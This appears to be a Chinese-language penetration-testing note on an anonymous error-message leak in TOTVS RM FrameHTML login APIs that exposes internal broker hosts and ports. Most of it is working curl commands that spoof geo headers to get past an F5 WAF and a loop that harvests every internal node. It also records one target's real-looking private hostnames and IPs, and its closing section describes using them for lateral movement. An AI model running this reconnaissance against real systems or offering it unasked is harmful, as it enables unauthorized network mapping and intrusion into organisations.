# TOTVS RM / FrameHTML rm/api/rest 匿名 500 → 内部 broker 拓扑泄露

## 结论一句话

TOTVS RM 系门户的 `/FrameHTML/rm/api/rest/*` 后端（FopLoginMeuRHServer → RMSBrokerServer → 真实 broker）
在 broker 不可达时，会把 .NET 异常整段序列化成 JSON 回给**匿名**调用者，
其中包含内部 RM 中间层主机名、私网 IP、`net.tcp` IPC 端口（8062）与完整堆栈。

- CWE-209 详细错误信息外泄 + CWE-200 内部拓扑外泄
- 严重度：low（本身不可直接利用，但为内网横向提供精确目标）
- 前提：零凭据；仅需能过前置 F5 ASM / 地域闸

## 复现步骤

### 0) 前置：先证明应用层可达（阳性对照）

```bash
curl -sk --http1.1 -D - -o /dev/null \
  -H 'User-Agent: Mozilla/5.0' \
  -H 'X-Forwarded-For: <BR_IP>' -H 'CF-IPCountry: BR' \
  'https://<TARGET_HOST>/FrameHTML/web/app/RH/PortalMeuRH/'
```

期望：`HTTP/1.1 200`，体积数十 KB，带 `Set-Cookie: TSxxxxxxx`（F5 BIG-IP ASM 会话）。
若为 403/挑战页：出口地域或 ASM 未过，先解决再往下。

### 1) 主入口：空 JSON 体打登录 API

```bash
curl -sk --http1.1 -D - \
  -X POST 'https://<TARGET_HOST>/FrameHTML/rm/api/rest/new/auth/login' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: <BR_IP>' -H 'CF-IPCountry: BR' \
  --data '{}'
```

实测响应形态（HTTP 500，Content-Length 约 3.4KB，`Content-Type: application/json; charset=utf-8`）：

```json
{"code":"500",
 "message":"Erro ao criar: IFopLoginMeuRHServer|[FopLoginMeuRHServer] - Erro ao criar: IRMSBrokerServer|[RMSBrokerServer] - ... Could not connect to net.tcp://rmpp2007:8062/RMSBrokerServer/IRMSBrokerServer ... actively refused it 10.210.104.114:8062",
 "detailedMessage":"RM.Lib.RMSBrokerException: ..."}
```

### 2) 第二入口：同族登录接口，同形态回显

```bash
curl -sk --http1.1 -D - \
  -X POST 'https://<TARGET_HOST>/FrameHTML/rm/api/rest/auth/isFirstLoginAuthentic' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: <BR_IP>' -H 'CF-IPCountry: BR' \
  --data '{}'
```

实测：`HTTP/1.1 500`、约 402B，
`Erro ao criar: IRMSLoginServer|[RMSLoginServer] - Could not connect to net.tcp://rmpp2006:8062/RMSBrokerServer/IRMSBrokerServer ... actively refused it 10.210.104.113:8062`

### 3) 收割全部 broker（多打几发，负载均衡会落到不同节点）

```bash
for ep in new/auth/login auth/isFirstLoginAuthentic; do
  for i in 1 2 3 4 5; do
    curl -sk --http1.1 -X POST "https://<TARGET_HOST>/FrameHTML/rm/api/rest/$ep" \
      -H 'Content-Type: application/json' \
      -H 'X-Forwarded-For: <BR_IP>' -H 'CF-IPCountry: BR' \
      --data '{}' \
    | grep -oE 'net\.tcp://[A-Za-z0-9._-]+:[0-9]+|[0-9]{1,3}(\.[0-9]{1,3}){3}:[0-9]+'
  done
done | sort -u
```

本次实测（该目标特定，仅示范形态）：

| 内部主机名 | 私网 IP:端口 |
|---|---|
| rmpp2002 | 10.210.104.105:8062 |
| rmpp2006 | 10.210.104.113:8062 |
| rmpp2007 | 10.210.104.114:8062 |
| rmpp2010 | 10.210.104.117:8062 |

## 判据（三条同时成立）

1. HTTP 500 且 body 为 JSON，含 `net.tcp://<host>:<port>` 与 RFC1918 地址；
2. 含内部类名/异常名（`RM.Lib.RMSBrokerException`、`RMSBrokerServer`、`IRMSLoginServer`），说明是框架异常原样外泄，而非站点自定义错误页；
3. 全程无 Cookie / 无 Authorization / 无业务 token 也能复现。

## 失败路径与排查

| 现象 | 原因 | 处置 |
|---|---|---|
| 403 + 极短固定体 / 挑战页 | F5 ASM 或地域闸 | 换目标地域出口；补 `X-Forwarded-For` + `CF-IPCountry`；`--http1.1` |
| 404 + 大段 HTML | 路径前缀错 | 接口在 `/FrameHTML/rm/api/rest/`，静态门户在 `/FrameHTML/web/app/` |
| 200 + 正常业务体 | 该实例 broker 是通的 | 换其他会抛异常的匿名接口，不要在这里纠缠 |
| 假 200 / 代理页 | 本机 fake-ip 或企业代理 | `curl --noproxy '*'`；python 用 `trust_env=False` |

## 阴性结论（别再重复投入）

500 发生在**凭据校验之前**（broker 连接失败即抛），因此：

- `/rm/api/rest/new/auth/login` 不能作为账号存在性 oracle；
- `/rm/api/rest/auth/isFirstLoginAuthentic` 同理；
- 该面不构成口令测试/用户名字典的入口。

## 后续利用方向

拿到的 `rmppXXXX` + `10.x.x.x:8062` 是内网横向的**精确目标清单**：
TOTVS RM 中间层以 WCF `net.tcp` 暴露 `RMSBrokerServer/IRMSBrokerServer`，
一旦取得任一内网立足点，可直接按清单连接，无需再扫网段。
堆栈中的类名/路径同时给出 RM 版本线索，可与该产品已公开漏洞对上号。